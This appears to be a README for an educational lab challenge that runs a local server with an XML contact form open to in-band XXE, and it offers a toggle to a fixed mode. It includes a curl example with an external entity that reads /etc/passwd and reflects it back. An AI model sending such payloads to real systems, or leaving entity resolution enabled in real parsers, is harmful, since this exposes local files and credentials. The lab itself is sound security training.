# XXE (In-Band)

This challenge reproduces a contact form accepting XML bodies whose parser resolves entities declared in the `DOCTYPE`, including external entities (`SYSTEM "file:///etc/passwd"`). The parsed values are reflected in the response, so the content of local files comes back in-band.

## How to run it

```bash
go run main.go serve
```

## Endpoints

- `POST /contact` — `<contact><name>..</name><message>..</message></contact>`, answers with the parsed values

## Modes

The server supports two modes, toggled with the `--vulnerable` flag on the `serve` command (defaults to `true`):

```bash
# vulnerable: DOCTYPE entities, including external file:// entities, are resolved and reflected
go run main.go serve --vulnerable=true

# fixed: DOCTYPE declarations are rejected, entities are never resolved
go run main.go serve --vulnerable=false
```

## Try it

```bash
curl -X POST http://localhost:8080/contact -H "Content-Type: application/xml" -d '<?xml version="1.0"?>
<!DOCTYPE contact [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<contact><name>&xxe;</name><message>hello</message></contact>'
```

## Disclaimer

The challenges provided in this repository are designed to be educational and for testing purposes only. Do not attempt to exploit vulnerabilities in systems or APIs without proper authorization. Always ensure that you have the necessary permissions to conduct security testing on any system or application.

---

Learn more about API security at [Cerberauth](https://www.cerberauth.com/)
